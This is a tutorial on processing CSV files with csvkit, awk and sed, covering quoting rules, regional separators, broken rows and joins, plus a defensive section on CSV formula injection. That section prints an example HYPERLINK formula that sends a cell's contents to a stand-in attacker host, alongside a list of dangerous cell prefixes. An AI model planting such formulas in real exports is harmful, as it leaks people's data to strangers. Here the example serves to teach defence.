# CSV done right

## What you'll learn
- What the rules of CSV are, and who breaks them
- How to choose rows and columns without tearing values apart
- How to deal with semicolons, decimal commas and broken rows
- Why a table can be an attack

## Rules that few people know
**CSV** means comma-separated values: one row per line, commas between the columns, and mostly a header in the first line. It is older than most programming languages, and every spreadsheet can write it. The rules were written down late, in RFC 4180:

| Case | Rule | Example |
|---|---|---|
| A normal value | As it is | `3001` |
| A value with a comma | In double quotes | `"Lindqvist, Berg AB"` |
| A value with a quote | In quotes, and the quote doubled | `"The ""Blue Anchor"""` |
| A value with a line end | In quotes, over several lines | `"Call before 10:00,` ... |

Because of the last rule, a line is not always a row. `wc -l` counts lines, and gets it wrong.

`cut`, `awk -F,` and `sort` do not know these rules. They work if you are sure that no value has a comma, a quote or a line end. If you are not sure, use a tool that reads real CSV.

## csvkit
**csvkit** is a set of small programs, written in Python. On a normal system, you install it with `sudo apt install csvkit` or `pipx install csvkit`.

| Program | Does |
|---|---|
| `csvcut -n file` | Show the numbers and names of the columns |
| `csvcut -c name,email file` | Take columns, by name or by number |
| `csvgrep -c country -m DE file` | Rows in which the column contains a text |
| `csvgrep -c note -r '^=' file` | Rows in which the column matches a pattern |
| `csvsort -c amount -r file` | Sort by a column, `-r` turns it around |
| `csvlook file` | A table for the screen |
| `csvstat file` | A summary of each column: kind, smallest, biggest, most common |
| `csvstat --count file` | The number of rows |
| `csvjson file` | Convert to JSON |
| `csvformat -T file` | Write it with another separator, here tabs |
| `csvjoin -c id a.csv b.csv` | Join two files, without sorting |

They read standard input too, so they fit into a pipe: `csvgrep ... | csvcut ... | csvlook`. The header stays, unlike with grep.

If you want to use cut or awk after all, change the separator to one that does not appear in the data: `csvformat -T file` writes tabs.

## Other separators
In many countries, the comma is the decimal sign: 45,50. Spreadsheets there separate the columns with a **semicolon** and still call the file CSV. Tell your tool with `-d ';'`:

```
csvformat -d ';' orders.csv > orders-std.csv
```

The amounts now stand in quotes, because they contain a comma.

But the comma in the numbers remains a trap. Many programs take it for a **thousands separator** and read `4551,89` as 455,189. You get no error, only a sum that is a hundred times too big:

```
csvstat --sum -c amount orders.csv             wrong
csvstat --sum -c amount -L de_DE orders.csv    right, -L names the language
```

With awk, you replace the comma with a dot first:

```
awk -F';' 'NR > 1 {sub(/,/, ".", $3); s += $3} END {printf "%.2f\n", s}' orders.csv
```

Dates have the same problem: 03.04.2026, 03/04/2026 and 04/03/2026 may all be the same day. Ask which one it is, and write 2026-04-03.

## Broken rows
If a program forgets the quotes, a name with a comma becomes two columns, and everything behind it moves by one. To find such rows, count the columns and compare with the header:

```
awk -F, 'NF != 3 {print FNR ": " $0}' import.csv
```

`FNR` is the number of the line. This simple test also reports good rows with a comma inside of quotes, so look at the result. Then repair the rows, and tell the people who made the file. Otherwise you do it again next week.

## Join
```
csvjoin --left -c customer,id orders-std.csv customers.csv
```

`-c customer,id` names the column in the first and in the second file. Without an option, only rows with a partner stay. `--left` keeps every row of the first file, and leaves the rest empty if there is no partner. Those are your open questions. `-I` keeps the values as they are and does not guess numbers.

## A table that attacks
A spreadsheet does not only show cells. If a cell begins with `=`, it is a **formula**. Some formulas can load things from the internet, or build a link that contains the content of other cells:

```
=HYPERLINK("http://login-harbourline.example/?u="&C12,"Open invoice")
```

It looks like a harmless link with the text "Open invoice". A click sends the content of cell C12 to a stranger. Somebody typed this text into a form on the website, and it waited in the database until a colleague exported it. This is called **CSV injection** or formula injection.

| Dangerous start of a cell | Why |
|---|---|
| `=` | A formula |
| `+`, `-` | Many spreadsheets see a formula too |
| `@` | An old form of a function |
| Tab, carriage return | Can hide one of the others |

What helps:

- Programs that write CSV put a `'` in front of such cells. Then the spreadsheet shows them as text. This changes the data, so do it only in files for people, not in files for other programs.
- Never click away the warnings of your spreadsheet without reading them.
- Open unknown files with `csvlook`, which only shows text.

A minus also stands in front of negative numbers and a plus in front of phone numbers. A blind rule would damage them, so choose the columns with care.

## Walkthrough
1. `csvstat --count customers.csv`
2. `csvlook customers.csv`
3. `csvcut -c email customers.csv > ~/emails.txt`
4. `csvgrep -c country -m DE customers.csv > ~/de.csv`
5. `csvformat -d ';' orders.csv > ~/orders-std.csv`
6. The sum with awk, or with `-L de_DE`
7. `awk -F, 'NF != 3' import.csv`
8. Put quotes around the two names, and save the file under the new name
9. `csvjoin --left -I -c customer,id ~/orders-std.csv customers.csv | csvgrep -c company -r '^$'`
10. `csvgrep -c note -r '^=' customers.csv`
11. `sed -E "s/,(\"?)=/,\1'=/" customers.csv > ~/customers-safe.csv`
12. `csvjson -i 2 customers.csv > ~/customers.json`

## Further reading
- [RFC 4180: common format for CSV files](https://www.rfc-editor.org/rfc/rfc4180)
- [csvkit documentation](https://csvkit.readthedocs.io/)
- [OWASP: CSV injection](https://owasp.org/www-community/attacks/CSV_Injection)
